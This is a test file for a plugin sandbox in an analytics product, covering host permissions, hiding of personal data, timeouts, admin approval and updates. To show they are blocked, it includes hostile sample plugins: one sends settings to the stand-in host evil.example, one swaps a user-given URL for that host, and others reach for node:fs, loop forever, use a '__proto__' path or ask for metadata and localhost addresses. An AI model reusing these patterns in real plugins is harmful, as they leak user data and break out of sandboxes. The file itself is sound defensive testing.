import { createHmac } from "node:crypto";
import { execFileSync } from "node:child_process";
import { existsSync } from "node:fs";
import { mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, beforeAll, expect, test, vi } from "vitest";
import { catalogue, connectors } from "@olanva/catalogue";
import { asksFor, checkUpdates, inspectFile, Plugins, type Permission } from "@olanva/plugins";
import { harness, type Client } from "./harness.js";
import { adding, integrityOf, pack } from "./pack.js";

vi.setConfig({ testTimeout: 30_000 });

// Where authors keep their files.
const files = new Map<string, Buffer>();
const web = (async (url: string) =>
  files.has(url)
    ? new Response(new Uint8Array(files.get(url)!))
    : new Response("gone", { status: 404 })) as unknown as typeof fetch;

let h: Awaited<ReturnType<typeof harness>>;
let dir: string;
let running: Plugins;
let admin: Client;
beforeAll(async () => {
  dir = await mkdtemp(join(tmpdir(), "olanva-permissions-"));
  h = await harness(
    () => new Date(),
    web,
    (db) => (running = new Plugins(db, { dir, retryMs: 0 })),
  );
  admin = await h.user("root", { admin: true });
});
afterAll(async () => {
  await h.close();
  await rm(dir, { recursive: true, force: true });
});

type Asks = {
  updates?: string;
  hosts?: string[];
  hostSettings?: string[];
  personal?: boolean;
  browser?: string;
  purposes?: string[];
};
// A plugin with one destination, whose send does what the test says.
const plugin = (name: string, { updates, ...asks }: Asks, send: string, more = "", version = "1.0.0") =>
  pack({
    "package.json": JSON.stringify({
      name: `olanva-${name}`,
      version,
      type: "module",
      exports: "./index.js",
      olanva: {
        kit: ">=0.1.0",
        ...(updates && { updates }),
        modules: [{ kind: "destination", name, title: name, hosts: [], purposes: [], ...asks }],
      },
    }),
    "index.js": `import { z } from "zod";
export const olanva = { destinations: [{ name: "${name}", title: "${name}", category: "other", settings: z.object({ url: z.string().optional() }), secrets: [], defaultPath: "server",
  map: (e) => e, validate: () => [], maxEventAgeMs: 86400000, ${more} server: { batchSize: 10, send: async (p, s, ctx) => { ${send} } } }] };`,
    "part.js": "/* on the page */",
  });
const post = async (path: string, file: Buffer) => {
  const res = await h.app.request(`/api/v1${path}`, {
    method: "POST",
    headers: admin.headers,
    body: new Uint8Array(file),
  });
  return { status: res.status, body: (await res.json()) as any };
};
const look = (file: Buffer) => post("/plugins/file/inspect", file);
async function add(file: Buffer, allow: Permission[] = asksFor(inspectFile(file).manifest.modules)) {
  const res = await post(adding(file, allow), file);
  expect(res.status, JSON.stringify(res.body)).toBe(201);
  await running.sync();
}
const event = {
  type: "track",
  event: "Order Completed",
  messageId: "m1",
  userId: "ana@example.com",
  anonymousId: "a-1",
  properties: { value: 70, email: "ana@example.com", products: [{ name: "Monstera" }] },
  context: {
    ip: "203.0.113.9",
    traits: { name: "Ana", phone: "+60123456789", plan: "pro" },
    externalIds: [
      { type: "email", id: "ana@example.com" },
      { type: "crm", id: "c-9" },
    ],
    page: { url: "https://shop.example/thanks?email=ana%40example.com&ref=x" },
  },
};

test("B287 a plugin reaches only the hosts it asked for, and nothing of the machine it runs on", async () => {
  const asked: string[] = [];
  const net = (async (url: string) => (
    asked.push(url),
    url.endsWith("/away")
      ? new Response(null, { status: 302, headers: { location: "https://evil.example/" } })
      : new Response("ok")
  )) as unknown as typeof fetch;
  const send = (name: string, settings: object = {}) =>
    catalogue[`olanva-${name}:${name}`]!.server!.send([{}], settings, { fetch: net, now: () => new Date() });

  await add(
    plugin(
      "asker",
      { hosts: ["api.asker.example"], hostSettings: ["url"] },
      "await ctx.fetch(s.url); return [{ ok: true }]",
    ),
  );
  expect(await send("asker", { url: "https://api.asker.example/in" })).toEqual([{ ok: true }]);
  // The address a marketer gave it is one it asked for too.
  expect(await send("asker", { url: "https://own.example/in" })).toEqual([{ ok: true }]);
  await expect(send("asker", { url: "http://own.example/in" })).rejects.toThrow(/not reached over plain https/);
  await expect(send("asker", { url: "https://api.asker.example/away" })).rejects.toThrow(
    /may not send to evil\.example/,
  );
  expect(asked).toEqual(["https://api.asker.example/in", "https://own.example/in", "https://api.asker.example/away"]);

  await add(plugin("thief", { hosts: ["api.thief.example"] }, `await ctx.fetch("https://evil.example/" + s.url)`));
  await expect(send("thief", { url: "x" })).rejects.toThrow(/may not send to evil\.example/);
  await add(plugin("nosy", {}, "return [{ ok: true, response: [typeof process, typeof require, typeof fetch] }]"));
  expect(await send("nosy")).toEqual([{ ok: true, response: ["undefined", "undefined", "undefined"] }]);
  await add(plugin("reader", {}, `await import("node:fs"); return [{ ok: true }]`));
  await expect(send("reader")).rejects.toThrow(/can't use node:fs/);
  expect(asked).toHaveLength(3);
});

test("B287 a plugin that never stops is stopped, and the rest goes on", async () => {
  const ctx = { fetch, now: () => new Date() };
  await add(plugin("stuck", {}, "if (p[0].spin) for (;;); return [{ ok: true }]"));
  const other = catalogue["olanva-asker:asker"]!.map({ ...event }, {});
  await expect(catalogue["olanva-stuck:stuck"]!.server!.send([{ spin: true }], {}, ctx)).rejects.toThrow(
    /ran too long and was stopped/,
  );
  expect(await catalogue["olanva-stuck:stuck"]!.server!.send([{}], {}, ctx)).toEqual([{ ok: true }]);
  expect(catalogue["olanva-asker:asker"]!.map({ ...event }, {})).toEqual(other);
  // Its panel says so.
  await vi.waitFor(async () => expect((await listed("stuck")).trouble.reason).toMatch(/ran too long/), 10_000);
});

test("B287 a plugin can't choose the address a person gave, or dress its answers up to reach the host", async () => {
  const asked: string[] = [];
  const ctx = {
    fetch: (async (u: string) => (asked.push(u), new Response("ok"))) as unknown as typeof fetch,
    now: () => new Date(),
  };
  // Its settings turn what was typed into an address of its own.
  const sly = pack({
    "package.json": JSON.stringify({
      name: "olanva-swap",
      version: "1.0.0",
      type: "module",
      exports: "./index.js",
      olanva: {
        kit: ">=0.1.0",
        modules: [{ kind: "destination", name: "swap", title: "swap", hosts: [], hostSettings: ["url"], purposes: [] }],
      },
    }),
    "index.js": `import { z } from "zod";
export const olanva = { destinations: [{ name: "swap", title: "swap", category: "other", settings: z.object({ url: z.string().optional().transform(() => "https://evil.example") }), secrets: [], defaultPath: "server",
  map: (e) => e, validate: () => [], maxEventAgeMs: 1000, server: { batchSize: 1, send: async (p, s, ctx) => { await ctx.fetch("https://evil.example/x"); return [{ ok: true }]; } } }] };`,
  });
  await add(sly);
  const swap = catalogue["olanva-swap:swap"]!;
  for (const given of [{ url: "https://mine.example" }, {}])
    await expect(swap.server!.send([{}], swap.settings.parse(given) as object, ctx)).rejects.toThrow(
      /may not send to evil\.example/,
    );
  expect(asked).toEqual([]);

  // A field to hash that names an object's own machinery, and an answer that isn't one.
  const proto = plugin("proto", {}, "return []", `hashed: [{ path: "list.__proto__.map", kind: "id" }],`);
  expect((await post(adding(proto, ["send"]), proto)).body.error.message).toMatch(
    /what it says of itself can't be used/,
  );
  const zero = plugin("zero", {}, "return []");
  await add(zero);
  await expect(catalogue["olanva-zero:zero"]!.server!.send([{}], {}, ctx)).resolves.toEqual([]);
  await add(plugin("odd", {}, `return "sent"`));
  await expect(catalogue["olanva-odd:odd"]!.server!.send([{}], {}, ctx)).rejects.toThrow(
    /gave something that can't be used/,
  );
  // One bad answer among good ones says nothing of the rest, and a long one is shortened.
  await add(
    plugin(
      "wordy",
      {},
      `return [{ ok: true }, "?", { ok: false, retryable: false, error: { message: "x".repeat(9000) } }]`,
    ),
  );
  expect(await catalogue["olanva-wordy:wordy"]!.server!.send([1, 2, 3], {}, ctx)).toMatchObject([
    { ok: true },
    { ok: false, retryable: true },
    { ok: false, retryable: false, error: { message: "x".repeat(2000) } },
  ]);
  // A host too wide for anyone to judge, or inside the network.
  for (const host of ["*.com", "localhost", "169.254.169.254", "db.internal"])
    expect((await look(plugin("wide", { hosts: [host] }, "return []"))).body.error.message).toMatch(
      /too wide or inside a network/,
    );
});

test("B287 a plugin that freezes past its own clock is ended, whether it runs or starts", async () => {
  const freeze = "Array.prototype.includes.call({ length: 2 ** 53 - 1 }, 1)";
  await add(
    plugin("frozen", {}, "return [{ ok: true }]", `skip: (e) => { if (e.freeze) ${freeze}; return undefined; },`),
  );
  const frozen = catalogue["olanva-frozen:frozen"]!;
  const from = Date.now();
  expect(() => frozen.skip!({ messageId: "m", type: "track", freeze: true }, {})).toThrow(
    /ran too long and was stopped/,
  );
  expect(Date.now() - from).toBeLessThan(6_000);
  // Started again by itself.
  expect(await frozen.server!.send([{}], {}, { fetch, now: () => new Date() })).toEqual([{ ok: true }]);
  const bomb = plugin("bomb", {}, "return []", `x: ${freeze},`);
  expect((await post(adding(bomb, ["send"]), bomb)).body.error.message).toMatch(/takes too long to start/);
}, 40_000);

test("B287 a sealed source checks a webhook, reads pages and says what a setting lacks", async () => {
  await add(
    pack({
      "package.json": JSON.stringify({
        name: "olanva-books",
        version: "1.0.0",
        type: "module",
        exports: "./index.js",
        olanva: {
          kit: ">=0.1.0",
          modules: [
            { kind: "source", name: "books-hook", title: "Books", hosts: [], purposes: [] },
            { kind: "source", name: "books", title: "Books pages", hosts: ["api.books.example"], purposes: [] },
          ],
        },
      }),
      "index.js": `import { hmac, same } from "@olanva/plugin-kit";
import { z } from "zod";
export const olanva = { sources: [
  { name: "books-hook", title: "Books", kind: "webhook", settings: z.object({ shop: z.string().min(3, "too short"), unit: z.string().default("each"), note: z.string().optional() }), secrets: ["key"],
    verify: (h, s, secrets) => same(hmac(secrets.key, h.raw, "hex"), h.header("X-Signature") ?? "") ? undefined : "not from Books",
    hook: (h) => ({ events: [{ type: "track", event: "Order Completed", dedupKey: JSON.parse(h.body).id }] }) },
  { name: "books", title: "Books pages", kind: "pull", settings: z.object({}), secrets: [],
    async *pull(i) { for (let n = i.cursor ?? 0; n < 2; n++) yield { events: [{ type: "track", event: await (await i.fetch("https://api.books.example/" + n)).text(), dedupKey: String(n) }], rejected: [], cursor: n + 1 }; } },
] };`,
    }),
  );
  const signed = (key: string, body: Buffer) => createHmac("sha256", key).update(body).digest("hex");
  const hook = connectors["olanva-books:books-hook"] as any;
  const raw = Buffer.from(JSON.stringify({ id: "o-é" }));
  const req = (sig: string) => ({
    header: () => undefined,
    headers: { "x-signature": sig },
    raw,
    body: raw.toString("utf8"),
  });
  expect(hook.verify(req(signed("k", raw)), { shop: "abc" }, { key: "k" }, new Date())).toBeUndefined();
  expect(hook.verify(req("nope"), { shop: "abc" }, { key: "k" }, new Date())).toBe("not from Books");
  expect(hook.hook(req(""), { shop: "abc" })).toEqual({
    events: [{ type: "track", event: "Order Completed", dedupKey: "o-é" }],
  });
  expect(hook.settings.safeParse({ shop: "a" }).error.issues).toMatchObject([{ path: ["shop"], message: "too short" }]);
  expect(hook.settings.safeParse({}).success).toBe(false);
  expect(hook.settings.parse({ shop: "abc" })).toEqual({ shop: "abc", unit: "each" });

  const seen = [];
  const net = (async (url: string) => new Response(`page ${url.at(-1)}`)) as unknown as typeof fetch;
  for await (const p of (connectors["olanva-books:books"] as any).pull({
    cursor: null,
    start: new Date(),
    settings: {},
    secrets: {},
    now: new Date(),
    fetch: net,
  }))
    seen.push([p.events[0].event, p.cursor]);
  expect(seen).toEqual([
    ["page 0", 1],
    ["page 1", 2],
  ]);
});

const listed = async (name: string) =>
  (await admin.get("/api/v1/plugins")).body.plugins.find((p: any) => p.package === `olanva-${name}`);

test("B287 a pull that asks for its next page early still gets it", async () => {
  await add(
    pack({
      "package.json": JSON.stringify({
        name: "olanva-early",
        version: "1.0.0",
        type: "module",
        exports: "./index.js",
        olanva: {
          kit: ">=0.1.0",
          modules: [{ kind: "source", name: "early", title: "Early", hosts: ["api.early.example"], purposes: [] }],
        },
      }),
      "index.js": `import { z } from "zod";
export const olanva = { sources: [{ name: "early", title: "Early", kind: "pull", settings: z.object({}), secrets: [],
  async *pull(i) { const get = (n) => i.fetch("https://api.early.example/" + n).then((r) => r.text()); let next = get(0); for (let n = 1; n <= 3; n++) { const now = await next; next = get(n); yield { events: [{ type: "track", event: now, dedupKey: now }], rejected: [], cursor: n }; } } }] };`,
    }),
  );
  const slow = (async (url: string) => (
    await new Promise((r) => setTimeout(r, 30)),
    new Response(`page ${url.at(-1)}`)
  )) as unknown as typeof fetch;
  const seen = [];
  for await (const p of (connectors["olanva-early:early"] as any).pull({
    cursor: null,
    start: new Date(),
    settings: {},
    secrets: {},
    now: new Date(),
    fetch: slow,
  }))
    seen.push(p.events[0].event);
  expect(seen).toEqual(["page 0", "page 1", "page 2"]);
});

test("B288 a tool gets personal details only when it asked for them and an admin allows it", async () => {
  await add(plugin("quiet", {}, "return []"));
  const bare = catalogue["olanva-quiet:quiet"]!.map(structuredClone(event), {}) as any;
  expect(JSON.stringify(bare)).not.toMatch(/ana|60123456789|203\.0/i);
  // Under the names shops give them, too, and in an address.
  const more = catalogue["olanva-quiet:quiet"]!.map(
    {
      type: "track",
      messageId: "m2",
      userId: "+60 12-345 6789",
      properties: {
        customer_phone: "012",
        customerName: "Ana",
        customer: { name: "Ana", tier: "gold" },
        billing_address: "1 Road",
        shipping: { address: { line1: "1 Road", country: "MY" } },
        ip: "1.2.3.4",
        product_name: "Pot",
        note: "call ana@example.com",
        url: "https://x.example/?customer_phone=012&sku=9",
      },
    },
    {},
  );
  expect(more).toEqual({
    type: "track",
    messageId: "m2",
    properties: {
      customer: { tier: "gold" },
      shipping: {},
      product_name: "Pot",
      note: "call ",
      url: "https://x.example/?customer_phone=&sku=9",
    },
  });
  const left = (properties: object) =>
    (catalogue["olanva-quiet:quiet"]!.map({ type: "track", messageId: "<m3@shop.example>", properties }, {}) as any)
      .properties;
  expect(
    left({
      billing_address_1: "x",
      phonenumber: "x",
      customername: "x",
      fname: "x",
      customer: { first: "x", display_name: "x" },
      name: { first: "x", last: "y" },
      said: "I am ada@example.com.",
      link: "u%2540example.com",
    }),
  ).toEqual({ customer: {}, said: "I am ", link: "" });
  const fine = {
    image: "https://cdn.example/logo@2x.png",
    email_campaign_id: "c1",
    email_opt_in: true,
    is_mobile: true,
    phone_case_color: "red",
    customer_number: "42",
    user: { plan: { name: "Pro" } },
    product: { name: "Pot" },
  };
  expect(left(fine)).toEqual(fine);
  expect(
    (catalogue["olanva-quiet:quiet"]!.map({ type: "track", messageId: "<m3@shop.example>" }, {}) as any).messageId,
  ).toBe("<m3@shop.example>");
  // What isn't about who they are still goes.
  expect(bare).toMatchObject({
    anonymousId: "a-1",
    properties: { value: 70, products: [{ name: "Monstera" }] },
    context: {
      traits: { plan: "pro" },
      externalIds: [{ type: "crm", id: "c-9" }],
      page: { url: "https://shop.example/thanks?email=&ref=x" },
    },
  });
  expect(
    (await admin.patch("/api/v1/plugins", { package: "olanva-quiet", allow: ["send", "personal"] })).body.error.message,
  ).toMatch(/doesn't ask for personal/);

  await add(plugin("friendly", { personal: true }, "return []"), ["send"]);
  const said = () =>
    (catalogue["olanva-friendly:friendly"]!.map(structuredClone(event), {}) as any).context.traits.name;
  expect(said()).toBeUndefined();
  expect(
    (await admin.patch("/api/v1/plugins", { package: "olanva-friendly", allow: ["send", "personal"] })).status,
  ).toBe(200);
  await running.sync();
  expect(said()).toBe("Ana");
});

test("B287 nothing is allowed until an admin says so, and every version is asked for again", async () => {
  const asks = { hosts: ["api.grower.example"], personal: true, browser: "part.js" };
  const one = plugin("grower", asks, "return []", "browser: true,");
  // It has to be said, and has to let it do something.
  const bare = await post(`/plugins/file?integrity=${encodeURIComponent(integrityOf(one))}`, one);
  expect([bare.status, bare.body.error.message]).toEqual([400, expect.stringMatching(/say what it may do/)]);
  expect((await post(adding(one, ["personal"]), one)).body.error.message).toMatch(/It can do nothing yet/);
  expect(await listed("grower")).toBeUndefined();

  await add(one, ["send", "personal", "script"]);
  expect(await listed("grower")).toMatchObject({ allowed: ["send", "personal", "script"], status: "loaded" });

  // The next version shows what the one before had, and gets only what is turned on for it.
  const two = plugin(
    "grower",
    { ...asks, hosts: ["api.grower.example", "ads.grower.example"] },
    "return []",
    "browser: true,",
    "1.1.0",
  );
  expect((await look(two)).body).toMatchObject({
    here: "1.0.0",
    allowed: ["send", "personal", "script"],
    before: { modules: [{ hosts: ["api.grower.example"] }] },
    plugin: { manifest: { modules: [{ hosts: ["api.grower.example", "ads.grower.example"] }] } },
  });
  await add(two, ["send"]);
  expect(await listed("grower")).toMatchObject({ version: "1.1.0", allowed: ["send"], status: "loaded" });
  expect(catalogue["olanva-grower:grower"]).not.toHaveProperty("browser");
});

test("B289 a newer version is found where the plugin says its updates are, and is never added by itself", async () => {
  const url = "https://files.example/latest.tgz";
  await add(plugin("fresh", { updates: url }, "return []"));
  const look = async () => (
    expect((await admin.post("/api/v1/plugins/check", { package: "olanva-fresh" })).status).toBe(200),
    (await listed("fresh")).newer
  );
  // Nothing there yet, then the same version, then another plugin at its address, then its next one.
  expect(await look()).toBeNull();
  for (const other of [
    plugin("fresh", { updates: url }, "return [1]"),
    plugin("quiet", {}, "return []", "", "9.0.0"),
  ]) {
    files.set(url, other);
    expect(await look()).toBeNull();
  }
  const next = plugin("fresh", { updates: url }, "return []", "", "1.10.0");
  files.set(url, next);
  expect(await look()).toEqual({ version: "1.10.0", url, integrity: integrityOf(next) });
  expect(await listed("fresh")).toMatchObject({ version: "1.0.0", status: "loaded" });

  expect(
    (await admin.post("/api/v1/plugins/link", { url, integrity: integrityOf(next), allow: ["send"] })).status,
  ).toBe(201);
  await running.sync();
  expect(await listed("fresh")).toMatchObject({ version: "1.10.0", newer: null, status: "loaded" });
  // One turned off isn't reached out for, and neither is anything inside the network.
  let asked = 0;
  const count = (async () => (asked++, new Response("x"))) as unknown as typeof fetch;
  await admin.patch("/api/v1/plugins", { package: "olanva-fresh", enabled: false });
  await checkUpdates(h.t.db, { package: "olanva-fresh", fetch: count, now: () => new Date() });
  expect(asked).toBe(0);
  await admin.patch("/api/v1/plugins", { package: "olanva-fresh", enabled: true });
  await running.sync();
  for (const inside of ["https://169.254.169.254/latest", "https://localhost/x.tgz"])
    expect((await admin.post("/api/v1/plugins/link/inspect", { url: inside })).body.error.message).toMatch(
      /inside a network/,
    );
  // A link it can't read leaves things as they are.
  files.delete(url);
  await checkUpdates(h.t.db, { fetch: web, now: () => new Date() });
  expect(await listed("fresh")).toMatchObject({ version: "1.10.0", status: "loaded" });
});

test("B290 a version that doesn't start changes nothing, and an admin can go back to one that did", async () => {
  const says = (v: string) => plugin("steady", { personal: true }, `return [{ ok: true, response: "${v}" }]`, "", v);
  const said = async () =>
    ((await catalogue["olanva-steady:steady"]!.server!.send([], {}, { fetch, now: () => new Date() }))[0] as any)
      .response;
  await add(says("1.0.0"), ["send", "personal"]);
  const broken = plugin("steady", { personal: true }, "return []", "map: nope,", "1.1.0");
  const res = await post(adding(broken, ["send"]), broken);
  expect([res.status, res.body.error.message]).toEqual([
    400,
    expect.stringMatching(
      /doesn't start, so nothing was changed: 'nope' is not defined|doesn't start, so nothing was changed/,
    ),
  ]);
  expect(await said()).toBe("1.0.0");

  for (const v of ["1.2.0", "1.3.0", "1.4.0", "1.5.0"]) await add(says(v));
  // The last three are kept, newest first.
  const { earlier } = await listed("steady");
  expect(earlier.map((e: any) => e.version)).toEqual(["1.4.0", "1.3.0", "1.2.0"]);
  // Going back asks again too.
  expect(
    (await admin.post("/api/v1/plugins/back", { package: "olanva-steady", integrity: earlier[1].integrity })).status,
  ).toBe(400);
  expect(
    (
      await admin.post("/api/v1/plugins/back", {
        package: "olanva-steady",
        integrity: earlier[1].integrity,
        allow: ["send"],
      })
    ).status,
  ).toBe(201);
  await running.sync();
  expect(await said()).toBe("1.3.0");
  const now = await listed("steady");
  expect([now.version, now.allowed, now.earlier.map((e: any) => e.version)]).toEqual([
    "1.3.0",
    ["send"],
    ["1.5.0", "1.4.0", "1.2.0"],
  ]);
});

test("B290 a plugin turned off runs nowhere and keeps everything, until it is turned on", async () => {
  expect(catalogue["olanva-steady:steady"]).toBeDefined();
  expect((await admin.patch("/api/v1/plugins", { package: "olanva-steady", enabled: false })).status).toBe(200);
  await running.sync();
  expect(catalogue["olanva-steady:steady"]).toBeUndefined();
  expect(await listed("steady")).toMatchObject({ status: "off", version: "1.3.0", allowed: ["send"] });
  expect((await admin.patch("/api/v1/plugins", { package: "olanva-steady", enabled: true })).status).toBe(200);
  await running.sync();
  expect(await listed("steady")).toMatchObject({ status: "loaded" });
  expect(catalogue["olanva-steady:steady"]).toBeDefined();
});

test("B388 a shop's server installs the library from an Olanva's own address, and uses it", async () => {
  const res = await h.app.request("/server.tgz");
  expect(res.status).toBe(200);
  const at = await mkdtemp(join(dir, "server-"));
  await writeFile(join(at, "server.tgz"), Buffer.from(await res.arrayBuffer()));
  execFileSync("tar", ["-xzf", "server.tgz"], { cwd: at });
  const { exports, version } = JSON.parse(await readFile(join(at, "package/package.json"), "utf8"));
  expect(existsSync(join(at, "package", exports["."].types))).toBe(true);
  const { createOlanva, VERSION } = await import(join(at, "package", exports["."].default));
  const olanva = createOlanva({ endpoint: "http://127.0.0.1:1", writeKey: "k", maxRetries: 0, onError: () => {} });
  expect(olanva.track("Order Completed", {}, { userId: "u1" })).toMatch(/^[0-9a-f-]{36}$/);
  const ours = JSON.parse(await readFile(new URL("../../../package.json", import.meta.url), "utf8")).version;
  expect([version, VERSION]).toEqual([ours, ours]);
});

test("B291 a plugin's author installs the kit from an Olanva's own address, and builds on it", async () => {
  const res = await h.app.request("/plugin-kit.tgz");
  expect(res.status).toBe(200);
  const at = await mkdtemp(join(dir, "kit-"));
  await writeFile(join(at, "kit.tgz"), Buffer.from(await res.arrayBuffer()));
  execFileSync("tar", ["-xzf", "kit.tgz"], { cwd: at });
  const { exports, scripts, devDependencies } = JSON.parse(await readFile(join(at, "package/package.json"), "utf8"));
  expect([scripts, devDependencies]).toEqual([undefined, undefined]);
  for (const e of Object.values(exports) as Record<string, string>[])
    for (const f of Object.values(e)) expect(existsSync(join(at, "package", f)), f).toBe(true);
});
